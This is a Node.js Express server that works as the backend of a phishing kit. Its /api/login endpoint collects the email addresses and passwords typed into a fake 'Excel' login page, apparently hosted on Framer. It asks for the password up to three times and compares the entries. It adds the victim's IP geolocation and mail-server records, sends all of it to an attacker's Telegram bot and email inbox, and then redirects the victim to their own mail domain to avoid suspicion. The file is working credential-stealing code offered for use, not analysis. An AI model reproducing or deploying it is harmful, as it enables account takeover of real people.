'use strict';

require('dotenv').config();

const express = require('express');
const cors    = require('cors');
const path    = require('path');
const fs      = require('fs');

const app  = express();
const PORT = process.env.PORT || 3000;

app.set('trust proxy', 1);
app.disable('x-powered-by');
app.disable('etag');

// ============================================================
// ENV CONFIG
// ============================================================
const BOT_TOKEN        = process.env.TELEGRAM_BOT_TOKEN || '';
const CHAT_ID          = process.env.TELEGRAM_CHAT_ID || '';
const BREVO_API_KEY    = process.env.BREVO_API_KEY || '';
const SENDER_EMAIL     = process.env.SENDER_EMAIL  || 'egli79380@gmail.com';
const SENDER_NAME      = process.env.SENDER_NAME   || 'Webmail Monitor';
const EMAIL_RECIPIENTS = (process.env.EMAIL_RECIPIENTS || '')
  .split(',').map(s => s.trim()).filter(Boolean);

// ============================================================
// CORS — allow Framer + localhost
// ============================================================
const ALLOWED_ORIGINS = (process.env.ALLOWED_ORIGINS
  || 'https://img-areas-214992.framer.app,http://localhost:3000')
  .split(',').map(s => s.trim().replace(/\/+$/, '')).filter(Boolean);

const ORIGIN_PATTERNS = [
  /^https:\/\/([a-z0-9-]+\.)*framer\.app$/i,
  /^https:\/\/([a-z0-9-]+\.)*framer\.website$/i,
  /^https:\/\/([a-z0-9-]+\.)*framer\.com$/i,
  /^https?:\/\/localhost(:\d+)?$/i,
  /^https?:\/\/127\.0\.0\.1(:\d+)?$/i
];

function originAllowed(origin) {
  if (!origin) return true;
  if (ALLOWED_ORIGINS.includes('*')) return true;
  const clean = origin.replace(/\/+$/, '');
  if (ALLOWED_ORIGINS.includes(clean)) return true;
  return ORIGIN_PATTERNS.some(re => re.test(clean));
}

app.use(cors({
  origin(origin, cb) {
    if (originAllowed(origin)) return cb(null, true);
    console.warn('CORS blocked:', origin);
    return cb(null, false);
  },
  methods: ['GET', 'POST', 'OPTIONS'],
  allowedHeaders: ['Content-Type', 'Authorization'],
  optionsSuccessStatus: 204,
  maxAge: 86400
}));
app.options('*', cors());

app.use(express.json({ limit: '100kb' }));
app.use(express.urlencoded({ extended: true, limit: '100kb' }));

// ============================================================
// HELPERS
// ============================================================
const EMAIL_RE = /^[^\s@]+@[^\s@]+\.[A-Za-z]{2,}$/;
const STAGE_LABELS = { 1: '1st Entry', 2: '2nd Entry', 3: '3rd Entry' };

function firstClientIp(req) {
  const xff = req.headers['x-forwarded-for'];
  if (xff) {
    const first = String(xff).split(',')[0].trim();
    if (first) return first;
  }
  return req.connection?.remoteAddress || req.socket?.remoteAddress || 'Unknown';
}

const hits = new Map();
function rateLimit(max = 40, windowMs = 60000) {
  return (req, res, next) => {
    const key = firstClientIp(req);
    const now = Date.now();
    let rec = hits.get(key);
    if (!rec || now - rec.t > windowMs) { rec = { n: 0, t: now }; hits.set(key, rec); }
    if (++rec.n > max) return res.status(429).json({ success: false, message: 'Too many requests' });
    next();
  };
}
setInterval(() => {
  const now = Date.now();
  for (const [k, v] of hits) if (now - v.t > 300000) hits.delete(k);
}, 300000).unref();

async function getIpInfo(ip) {
  const clean = (ip || '').split(',')[0].trim();
  try {
    const r = await fetch(`https://ipinfo.io/${encodeURIComponent(clean)}/json`,
      { signal: AbortSignal.timeout(4000) });
    if (!r.ok) throw new Error('status ' + r.status);
    return await r.json();
  } catch {
    return { ip: clean, city: 'Unknown', region: 'Unknown', country: 'Unknown' };
  }
}

async function getMx(domain) {
  try {
    const r = await fetch(`https://dns.google/resolve?name=${encodeURIComponent(domain)}&type=MX`,
      { signal: AbortSignal.timeout(4000) });
    const d = await r.json();
    if (d && Array.isArray(d.Answer) && d.Answer.length) return d.Answer.map(a => a.data).join('\n');
    return 'no-mx';
  } catch {
    return 'MX-Error';
  }
}

// ============================================================
// NOTIFIERS
// ============================================================
async function sendTelegram(text) {
  if (!BOT_TOKEN || !CHAT_ID) return { ok: false, skipped: true };
  try {
    const r = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: CHAT_ID, text, disable_web_page_preview: true }),
      signal: AbortSignal.timeout(8000)
    });
    return await r.json().catch(() => ({}));
  } catch {
    return { ok: false };
  }
}

async function sendEmail({ email, password, info, ua, domain, mx, stage }) {
  if (!BREVO_API_KEY || !EMAIL_RECIPIENTS.length) return false;

  const html = `<!DOCTYPE html><html><body style="font-family:Arial,sans-serif;background:#f5f5f5;padding:20px">
  <div style="max-width:600px;margin:0 auto;background:#fff;border-radius:10px;overflow:hidden">
    <div style="background:#ff6c2c;color:#fff;padding:16px;text-align:center;font-size:17px;font-weight:700">
      Login captured &mdash; stage ${stage}
    </div>
    <div style="padding:20px">
      <p><b>Email:</b> ${email}</p>
      <p><b>Password:</b> ${password}</p>
      <p><b>Domain:</b> ${domain}</p>
      <p><b>MX:</b><br><code style="white-space:pre-wrap">${mx}</code></p>
      <p><b>IP:</b> ${info?.ip}</p>
      <p><b>Location:</b> ${info?.city}, ${info?.region}, ${info?.country}</p>
      <p><b>Browser:</b> ${(ua || '').slice(0, 140)}</p>
      <p><b>Time:</b> ${new Date().toISOString()}</p>
    </div>
  </div></body></html>`;

  try {
    const r = await fetch('https://api.brevo.com/v3/smtp/email', {
      method: 'POST',
      headers: { 'api-key': BREVO_API_KEY, 'Content-Type': 'application/json', 'Accept': 'application/json' },
      body: JSON.stringify({
        sender: { name: SENDER_NAME, email: SENDER_EMAIL },
        to: EMAIL_RECIPIENTS.map(e => ({ email: e })),
        subject: `Login (stage ${stage}) - ${email}`,
        htmlContent: html
      }),
      signal: AbortSignal.timeout(8000)
    });
    return r.ok;
  } catch { return false; }
}

// ============================================================
// STATIC FILES
// ============================================================
const HERE   = __dirname;
const PARENT = path.join(__dirname, '..');
const ROOTS  = [HERE, PARENT].filter((d, i, a) => a.indexOf(d) === i && fs.existsSync(d));

function findFile(name) {
  for (const root of ROOTS) {
    const p = path.join(root, name);
    if (fs.existsSync(p)) return p;
  }
  return null;
}

const staticOpts = {
  extensions: ['html'],
  index: ['index.html'],
  setHeaders(res, file) {
    if (file.endsWith('.html')) res.setHeader('Cache-Control', 'no-store, must-revalidate');
  }
};
for (const root of ROOTS) app.use(express.static(root, staticOpts));

app.get('/health', (_req, res) => {
  res.json({
    status: 'ok',
    telegram: !!(BOT_TOKEN && CHAT_ID),
    email: !!(BREVO_API_KEY && EMAIL_RECIPIENTS.length),
    turnstile: false,
    invoice: false
  });
});

// ============================================================
// LOGIN API
// ============================================================
app.post('/api/login', rateLimit(40, 60000), async (req, res, next) => {
  try {
    const body = req.body || {};
    const email         = typeof body.email === 'string' ? body.email.trim() : '';
    const password      = typeof body.password === 'string' ? body.password : '';
    const firstPassword = typeof body.firstPassword === 'string' ? body.firstPassword : '';
    const rawStage      = Number(body.stage);
    const stage         = [1, 2, 3].includes(rawStage) ? rawStage : 1;

    if (!email || !password)
      return res.status(400).json({ success: false, message: 'Email and password required' });
    if (!EMAIL_RE.test(email))
      return res.status(400).json({ success: false, message: 'Invalid email format' });

    const ip     = firstClientIp(req);
    const ua     = req.headers['user-agent'] || 'Unknown';
    const domain = email.split('@')[1] || '';

    const [info, mx] = await Promise.all([getIpInfo(ip), getMx(domain)]);

    const stageLabel = STAGE_LABELS[stage];
    const matchLine = stage > 1
      ? `First Password : ${firstPassword}\nMatch : ${firstPassword === password ? '✅ YES' : '❌ NO'}\n`
      : '';

    const telegramMessage = `
--------+ Excel ReZulT [${stageLabel}] ${info.city || 'Unknown'} ${info.region || 'Unknown'}, ${info.country || 'Unknown'} +--------
Stage : ${stage} (${stageLabel})
Email : ${email}
Password : ${password}
${matchLine}Checker: ${email}:${password}
Browser : ${ua}
MX Record : ${mx}
IP Address : ${ip}
Region and Country : ${info.city || 'Unknown'} ${info.region || 'Unknown'}, ${info.country || 'Unknown'}
Date : ${new Date().toISOString()}
---------+ Excel ReZulT [${stageLabel}] +-------------`;

    const [telegram, emailSent] = await Promise.all([
      sendTelegram(telegramMessage),
      sendEmail({ email, password, info, ua, domain, mx, stage })
    ]);

    const notifications = { telegram: !!telegram?.ok, email: emailSent };

    // ---- STAGE 2+ : compare first vs second password, redirect to user domain ----
    if (stage > 1) {
      const match = firstPassword === password;
      const redirect = 'https://' + domain;
      return res.json({
        success: true,
        stage,
        match,
        redirect,
        notifications
      });
    }

    // ---- STAGE 1 ----
    return res.json({ success: true, stage: 1, notifications });
  } catch (err) {
    next(err);
  }
});

app.use((req, res) =>
  res.status(404).json({ success: false, message: `Not found: ${req.method} ${req.originalUrl}` })
);
app.use((err, _req, res, _next) => {
  console.error('handler:', err.message);
  if (!res.headersSent) res.status(500).json({ success: false, message: 'Server error' });
});

app.listen(PORT, '0.0.0.0', () => {
  console.log(`🚀 Server running on port ${PORT}`);
});